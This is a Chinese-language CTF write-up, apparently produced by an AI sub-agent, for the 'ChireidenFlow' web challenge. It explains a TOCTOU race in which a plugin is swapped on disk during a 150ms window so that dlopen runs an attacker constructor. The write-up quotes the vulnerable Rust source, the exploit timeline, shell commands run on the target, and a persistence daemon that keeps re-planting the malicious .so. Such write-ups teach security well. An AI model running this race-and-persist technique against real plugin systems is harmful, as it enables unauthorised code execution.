# SUSCTF@2026 正赛 266 «ChireidenFlow»（Web/Medium 599）完整题解

**flag：`susctf{CH1REldENa31f3fa3ba5d6}`**（远程 setuid `/readflag` 取出，**wave0 首波命中**，lead=20ms）

## 0. 一句话 / 定性

题面说「平台对每个上传的插件做**逐字节 SHA-256 白名单审核**，只有官方构建的插件才能过审😁」——
很容易被引到哈希碰撞那条死路（SHA-256 无碰撞可用）。真正的洞是**检查对象 ≠ 使用对象**：

- 审核的结论 `approved` 被存成**内存 map 里的一个布尔**（`app.rs`）；
- 而加载时 `load_plugin()` 先读这个内存布尔，**然后 `sleep(150ms)`**，之后才去**磁盘**上
  `copy(plugins/<name>.so)` 并 `dlopen`（`engine.rs`）；
- 更妙的是自愈逻辑 `schedule_reseed()` **先写盘、后置 `approved=true`** —— 等于出题人白送一个
  「**内存可信 + 磁盘可控**」的时间窗。

于是「让 `dlopen` 执行我的字节」只差一件事：**在那 150ms 里把磁盘上的 `<name>.so` 换成我的**。
而 `publish` 正好就是「把上传字节写进 `plugins/<name>.so`」的那把钥匙。

## 1. 题面与附件

- 题面：地灵殿信息部上线内部积木编排平台 **ChireidenFlow**；值班者把自研**原生插件**（Rust 编译的 `.so`）
  发布到积木市场，再用「调用扩展」积木在编排流程里加载它们。**逐字节 SHA-256 白名单审核**。
- 附件：`ChireidenFlow_source.zip`（3917 B）→ 四个文件，全是要害：
  `main.rs`(206 B) / `model.rs`(781 B) / `app.rs`(3945 B) / `engine.rs`(4424 B)。
- 服务：`axum` on `0.0.0.0:8080`（`main.rs:7`），`DefaultBodyLimit::max(64MB)`。
- 路由（`app.rs:86-93`）：`GET /`、`/app.css`、`/app.js`、`GET /api/market`、
  `POST /api/market/publish?name=&version=`、`POST /api/flow/run`。**没有任何鉴权**。
- 常量（`engine.rs:12-15`）：`PLUGINS_DIR=/opt/chireiden/plugins`、`WHITELIST=/opt/chireiden/whitelist`、
  `OFFICIAL_DIR=/opt/chireiden/official`、`RESEED_DELAY_MS=2000`。

先排掉的两条死路（读源码即可否掉，别浪费时间）：

| 想法 | 为什么不通 |
|---|---|
| 找 SHA-256 碰撞 / 长度扩展 | 白名单条目就是官方 `.so` 的逐字节 sha（真机实测 `5d42defb…` 与 market 一致），无碰撞可用 |
| 文件名穿越（`../`、软链、`..%2f`） | `valid_name()` 只放 `[A-Za-z0-9_-]`，`/` 与 `.` 全被拒（`app.rs:15-17`） |
| 抢 `.pub-<name>` 共享临时文件 | 那条路要求「某个 body 的 sha 在白名单里」，而官方 `.so` 字节拿不到（没有下载路由） |

## 2. 源码解剖：错位点在哪两处

### 2.1 `publish`：审核算的是**上传字节**，结论存**内存**（`app.rs:45-67`）

```rust
let sha = sha256_hex(&body);
let final_path = format!("{}/{}.so", PLUGINS_DIR, name);
let tmp = format!("{}/.pub-{}", PLUGINS_DIR, name);
if std::fs::write(&tmp, &body).is_err() || std::fs::rename(&tmp, &final_path).is_err() { /* 500 */ }
let approved = load_whitelist().contains(&sha);                 // ← 只按“这次上传的字节”判定
st.plugins.lock().unwrap().insert(name.clone(), Plugin { approved, sha, version });  // ← 结论进内存
if !approved { crate::engine::schedule_reseed(&st, &name); }    // ← 非官方 → 2s 后自愈
```

### 2.2 `load_plugin`：检查在内存、使用在 150ms 后的磁盘（`engine.rs:77-102`）

```rust
pub async fn load_plugin(st: &AppState, name: &str, input: &str) -> String {
    let approved = st.plugins.lock().unwrap().get(name).map(|p| p.approved).unwrap_or(false);
    if !approved { return format!("plugin[{}]: rejected (not approved)", name); }   // ① 检查：内存
    tokio::time::sleep(Duration::from_millis(150)).await;                           // ② 窗口：150ms
    let base = Path::new(PLUGINS_DIR);
    let so  = base.join(format!("{}.so",  name));
    let out = base.join(format!("{}.out", name));
    let _ = std::fs::remove_file(&out);
    let _ = std::fs::write(base.join(format!("{}.in", name)), input);               // ③ 输入落盘
    let n = LOAD_SEQ.fetch_add(1, Ordering::SeqCst);
    let tmp = base.join(format!(".load-{}-{}.so", name, n));
    if std::fs::copy(&so, &tmp).is_ok() {                                           // ④ 使用：磁盘字节
        if let Ok(c) = CString::new(tmp.to_string_lossy().as_ref()) {
            unsafe { dlopen(c.as_ptr(), RTLD_NOW); }                                 // ⑤ 构造函数 = 代码执行
        }
        let _ = std::fs::remove_file(&tmp);
    }
    std::fs::read_to_string(&out).unwrap_or_else(|_| format!("plugin[{}]: loaded (no output)", name))
}
```

**注意 ④ 不是直接 `dlopen(so)`，而是先 `copy` 到临时名再 `dlopen`** —— 这不改变结论（copy 读的仍是那一刻的磁盘字节），
但它决定了 payload 的自定位方式（见 §6、§7）。

### 2.3 `schedule_reseed`：先写盘、后置标志（`engine.rs:105-133`）

```rust
pub fn schedule_reseed(st: &AppState, name: &str) {
    let official = Path::new(OFFICIAL_DIR).join(format!("{}.so", name));
    if !official.exists() { return; }            // ← 只有“官方也有同名构建”的名字才会自愈
    ...
    tokio::spawn(async move {
        tokio::time::sleep(Duration::from_millis(RESEED_DELAY_MS)).await;   // 2000ms
        if let Ok(bytes) = std::fs::read(&src) {
            let _ = std::fs::write(&dst, &bytes);                            // ① 先写盘（官方字节）
            let sha = sha256_hex(&bytes);
            if let Ok(mut m) = st.plugins.lock() {
                m.insert(name.clone(), Plugin { approved: true, sha, version: "official".into() });  // ② 后置标志
            }
        }
        ...
    });
}
```

**这就是本题的「送分点」**：①→② 之间没有任何 `await`，但两件事落在**不同步的语义对象**上
（文件系统 vs 内存 map）。只要在 ① 之后、② 之前把磁盘换掉，或更省事——**在 ② 完成之后、下一次
`load_plugin` 的 150ms 窗口里**把磁盘换掉，内存的 `approved=true` 就一直替我背书。

而 `schedule_reseed` 的触发条件是「上传的名字在 `/opt/chireiden/official/` 里有同名 `.so`」——
这份名单**白送**：`seed_plugins()`（`engine.rs:38-58`）启动时扫 `PLUGINS_DIR`，把官方件的 `version` 标成
`"official"`，`GET /api/market` 直接列出来。

## 3. 完整利用链（可照抄的时间线）

真机 market 只有一个官方件：`echo`

```json
{"ok": true, "plugins": [{"approved": true, "name": "echo", "sha": "5d42defbbbba", "version": "official"}]}
```

时间线（`exploit.py` 的一次 wave；`T` 为 wave 起点的本地时间）：

| 时刻 | 动作 | 目标状态 |
|---|---|---|
| `T+0` | `POST /api/market/publish?name=echo&version=1.0`，body=垃圾 | `approved=false`；reseed 定时在 `+2000ms` |
| `T+2.4s` | `GET /api/market` 复核 | `echo approved=true`（内存已可信、磁盘=官方 `echo.so`） |
| `T+2.4s` | 发 `POST /api/flow/run` `{"steps":[{"kind":"plugin","name":"echo","input":"<shell 脚本>"}]}` | 读到内存 `approved=true` → 开始 `sleep(150ms)` |
| `T+2.42s` | **lead=20ms** → `POST /api/market/publish?name=echo`，body=`payload_raw.so`(18984 B) | `rename(.pub-echo → echo.so)` 落盘换人；内存被置 `approved=false`（**无所谓，检查已经过了**） |
| `T+2.55s` | 服务端 `copy(echo.so → .load-echo-N.so)` → `dlopen(RTLD_NOW)` | 拷到的是**我的字节** → 构造函数执行 = RCE |
| 同刻 | payload ctor：把 step 的 `input` 当 shell 脚本跑，stdout 写 `echo.out` | `load_plugin` 末尾 `read_to_string(out)` 把结果当**这一步的输出**返回 |

真机实测输出（wave 起手式）：

```
[*] market: {"ok": true, "plugins": [{"approved": true, "name": "echo", "sha": "5d42defbbbba", "version": "official"}]}
[*] candidate names: ['echo']

[*] wave 0: arming reseed on ['echo']
    echo: approved=True
[*] wave 0: racing 1 names
    [echo] lead=20ms
[+] echo: payload executed
```

拿到 RCE 之后（竞态命中那次的回显）：

```
[0] plugin echo -> === chireiden raw pwn :: name=echo dir=/opt/chireiden/plugins self=/opt/chireiden/plugins/.load-echo-0.so selflen=18984 ===
--- .in ---
id; echo ---; cat /flag* 2>/dev/null; echo ---; ls -la /
--- exec ---
uid=1000(app) gid=1000(app) groups=1000(app)
---
---
total 36
...
-r--------   1 root root    30 Oct 16 10:54 flag
-r-sr-xr-x   1 root root 14512 Oct 12 14:05 readflag
```

`/flag` 是 `-r-------- root`，`cat` 空 —— 但根目录躺着 **setuid 读旗助手 `/readflag`**（`-r-sr-xr-x root`），
直接跑它：

```
/readflag; echo RC=True; /readflag 2>&1 | xxd | head -4
--- exec ---
susctf{CH1REldENa31f3fa3ba5d6}RC=True
```

（`RC=True` 是驱动侧 PowerShell 把 `$?` 提前展开的副作用，与本洞无关；`xxd` 在镜像里不存在所以那半句无输出。）

### 3.1 持续性：从「一次窗口」升级成「免竞态 shell」

payload 构造函数里再 `fork` 一个守护进程，每 300ms 把保存的自身字节**先写 `.rp<name>` 再 `rename`** 回
`<name>.so`（rename 原子，保证宿主 copy 到的永远是完整件）。于是 2s 后 reseed 把磁盘改回官方，
300ms 内又被我改回来 —— 而内存 `approved` 已被 reseed 置 `true` 且**再也不会被翻回去**
（后续不再 publish），从此每条 `flow/run` 都是一条命令：

```bash
python exploit.py http://127.0.0.1:18090 --run echo "/readflag"
```

## 4. 证据链（全部为已落盘的真实回显）

首次取旗 —— `real_readflag.log`（逐字）：

```
[0] plugin echo -> === chireiden raw pwn :: name=echo dir=/opt/chireiden/plugins self=/opt/chireiden/plugins/.load-echo-1.so selflen=18984 ===
--- .in ---
/readflag; echo RC=True; /readflag 2>&1 | xxd | head -4
--- exec ---
susctf{CH1REldENa31f3fa3ba5d6}RC=True
```

同一次回显里顺带确认白名单真值（与 market 的 sha 前缀一致）：

```
--- whitelist ---
  [read] /opt/chireiden/whitelist
5d42defbbbba7e8595acabb9435386ceeda01f5038376203016a14e622d7391d
```

**旁路佐证**（不依赖平台、不依赖我自己的解析）—— `real_bytes.log`：

```
BYTES=30
SHA=a158ef75be202ae07c596fbac10a49638b4b6711bbde1e9fb82236adc1b3e6cd  -
FLAGFILE=30 400 root
```

即 `/readflag | wc -c` = **30** = `stat -c '%s' /flag` = 30 = flag 字符串长度
→ 拿到的是**整面旗**而不是被截断的前缀；复核者可用上面这个 sha256 独立校验。

**二次独立复现** —— `real_repro.log`：`REPRO1` / `REPRO2` 两次调用 `/readflag` 输出同一串。

**原始 JSON 回显**：`raw/run_1792148113.json`（`/api/flow/run` 的原始响应）、
`raw/race_echo.json`（竞态命中那次）、`real_run2.log`（wave0 全过程）。
flag 由主控（单一写者）核对并提交到账（556 分）；本子代理**未提交**。

## 5. 三条「源码级硬约束」（本题精华，mock 与真机差异的真正来源）

这三条都不是「本机环境问题」，而是**宿主源码决定的行为**，不处理就白忙：

1. **`.out` 必须严格合法 UTF-8。**
   `engine.rs:102` 是 `std::fs::read_to_string(&out).unwrap_or_else(|_| "loaded (no output)")` ——
   只要 `.out` 里有**一个非法 UTF-8 字节**，整条输出被**静默丢弃**，你只会看到 `loaded (no output)`。
   我第一版 payload 把 `flag*` 命名的 ELF/二进制文件也 dump 进 `.out`，回显全丢。
   → payload 所有输出过一层 **UTF-8 防火墙**（按 Rust `str::from_utf8` 的同款规则校验：拒 overlong、
   拒代理对 `ED A0..`、拒 `> U+10FFFF`，非法字节替换为 `?`）；shell 输出**不能**直接 `dup2` 到 `.out`，
   要走 `pipe` 读回来再落盘。
2. **`/proc/self/maps` 里的 `.load-*` 条目会累积。**
   服务端从不 `dlclose`，同一插件反复 load 后 maps 里躺着一串 `.load-echo-0/1/2…so`，
   排在最前（最低地址）的往往是**早就被删掉的旧副本**——照着它去读自身字节会得到 0 长度，
   守护进程就起不来（真机表现为「第一次执行成功、之后没有持久性」）。
   → 取「**最后一个仍然存在的**」条目；更稳的兜底是取 `<plugins>/` 下**最新写入的 `<name>.in`**
   （`load_plugin` 在 copy 之前刚写，用 `newfstatat` 比 mtime，依旧不需要 libc）。
3. **同名并发 `flow/run` 会互删 `<name>.out`。**
   `load_plugin` 在 sleep 之后第一件事就是 `remove_file(out)`；两条同名的 flow 并发时，
   先落地的那条会被后到的删掉文件（或读到 0 字节）→ 现象是「明明 payload 跑了，回显却是 `loaded (no output)`」。
   → **并行度只能来自不同插件名**，同一个名字一次只发一条 flow（本题真机只有 `echo` 一个名字，
   于是并行度=1，靠 `lead` 多档扫描 + 多波重试保证命中率）。

## 6. payload 设计（`payload_raw.c` → `payload_raw.so`，18984 B）

- **零导入符号**：`gcc -O2 -shared -fPIC -nostdlib -ffreestanding -fno-stack-protector -fno-builtin`
  + 内联汇编裸 `syscall`。`readelf --dyn-syms` 里没有任何 `UND` 符号，`GLIBC_*` 版本需求为空
  → **glibc / musl 通吃**，`RTLD_NOW` 不会因为符号版本失败。
  （反面教材：第一版用 libc，`stat/lstat` 带出 `GLIBC_2.33` 需求 —— 镜像若更旧，`dlopen` 直接失败。）
  `__attribute__((constructor))` 在 `-nostdlib` 下照样进 `.init_array`，实测会被 `dlopen` 调用。
- **自定位**：从 `/proc/self/maps` 找 `.load-<name>-<n>.so`（取最后一个仍存在的条目），
  由此派生 `<name>.in` / `<name>.out` 的路径 —— 这样 payload 与「宿主怎么给临时件命名」解耦，
  真机若改了临时件命名规则，还能退到「最新 `.in`」兜底。
- **取指令**：把 flow step 的 `input` 当 shell 脚本执行（`fork` + `pipe` + `execve("/bin/sh","-c",...)`），
  stdout/stderr 经 UTF-8 防火墙写进 `<name>.out` → 宿主把它当这一步的输出返回，**一次请求一条命令**。
- **兜底（无 shell 也能取证）**：原生实现目录列举（`getdents64`）、文件读取、`/` 下 3 层内
  名字含 `flag` 的文本文件 dump、`/proc/self/environ` —— 没有 `/bin/sh` 也不会一无所获。
- **持久化**：fork 守护进程，300ms 一轮 `写 .rp<name>` + `rename` 回 `<name>.so`（原子替换）。
- **零依赖交付**：单文件 `.c`，真机不需要编译（我本机 WSL `gcc` 编好 18KB 的 `.so`，走 publish 上传即可）。

## 7. 可复用：怎么系统性地找这类 TOCTOU

**起手三问**（拿任何「有审核/有白名单/有沙箱」的源码都问一遍）：

1. **审核读的是哪个对象？使用读的是哪个对象？**（内存 map / 数据库行 / 磁盘文件 / 另一个 fd —— 只要不是同一个，就有戏）
2. **两个对象的更新时间点差多少？** 本题 `sleep(150ms)` 是源码里明写的窗口；
   异步代码里凡 `await`/`sleep`/IO 出现在「检查」与「使用」之间，都要量一下。
3. **谁有权改「使用对象」？** 本题是`publish`（把上传字节写进 `plugins/<name>.so`）——
   审核接口自己就是篡改接口，这是最经典的组合。

**再加一问**：**approved=true 是怎么来的？**
本题的答案不是「上传了合法文件」，而是**自愈逻辑**：`schedule_reseed` 先写盘、后置标志。
凡是「回滚/自愈/重放」代码，都要检查它的**写入顺序**——先动资源再动状态标志，
就等于给攻击者留了一个「状态已可信、资源还能动」的窗口。

**真机上还要处理的三件事**（本题踩全了）：输出编码（§5.1）、宿主自定位对象的累积与陈旧（§5.2）、
资源争用导致的输出互相覆盖（§5.3）。

**做法论**：先写一个**1:1 复刻语义的本地 mock**（本题 `mock_server.py` 只用了 `http.server` + `ctypes.CDLL`，
把 150ms 窗口、2s reseed、`dlopen` 全照抄），在本地把链条连成 100% 可复现；
再把「源码级硬约束」逐条对照真机 —— 真机首波命中就是这一步的回报。

## 8. 结论

`ChireidenFlow` 的「SHA-256 白名单」在**算法上是硬的**（无碰撞可用），但实现把审核结论存成了内存布尔，
加载却在 150ms 后从磁盘取字节，且自愈逻辑「先写盘、后置标志」——
三者叠起来构成一条教科书式的 **TOCTOU**：先让内存可信（等 reseed），再在窗口内用 `publish` 换盘，
`dlopen` 执行的就是攻击者的构造函数。RCE（`uid=1000(app)`）之后，根目录的 setuid `/readflag`
就是出题人给的读旗接口。

**flag：`susctf{CH1REldENa31f3fa3ba5d6}`**

## 9. 附：产物与复现

```
exp/seusus-ctf/266-ChireidenFlow/
├── payload_raw.c / payload_raw.so   # 零导入符号 payload（主用）
├── payload.c / payload.so           # glibc 版（备用，dl_iterate_phdr 自定位）
├── exploit.py                       # 全链：arm reseed → 150ms 窗口竞态（lead 多档扫描）→ 持久 shell
├── post.py                          # 取证扫荡（flag 直取 + grep -rIoh 'SUSCTF{[^}]*}' /）
├── mock_server.py                   # 1:1 语义复刻 app.rs/engine.rs（150ms/2s/dlopen/UTF-8 严格读）
├── harness.c                        # 本地 copy+dlopen 夹具
├── LEDGER.md / flag-ledger.md       # 解题台账 / flag 台账
├── real_run2.log real_readflag.log real_repro.log real_bytes.log   # 真机证据
└── raw/*.json                       # /api/flow/run 原始回显
```

复现命令（隧道：`node wsrx-httpd.mjs <traffic> 8080 18090`）：

```bash
python exploit.py http://127.0.0.1:18090                 # 首波 ~3s 命中，拿 RCE + 守护进程
python exploit.py http://127.0.0.1:18090 --run echo "/readflag"     # 持久 shell 取旗
python post.py    http://127.0.0.1:18090 echo            # 取证扫荡
```

**坑位速查**：`read_to_string` 吞非 UTF-8 → UTF-8 防火墙；maps 旧条目 → 取最后仍存在的；
同名 `.out` 互删 → 并行只靠不同插件名；隧道每请求一次 WS 且 60s 上限 → 客户端要能重试；
`/flag` 读不了先看 setuid 助手，别去挖内核。
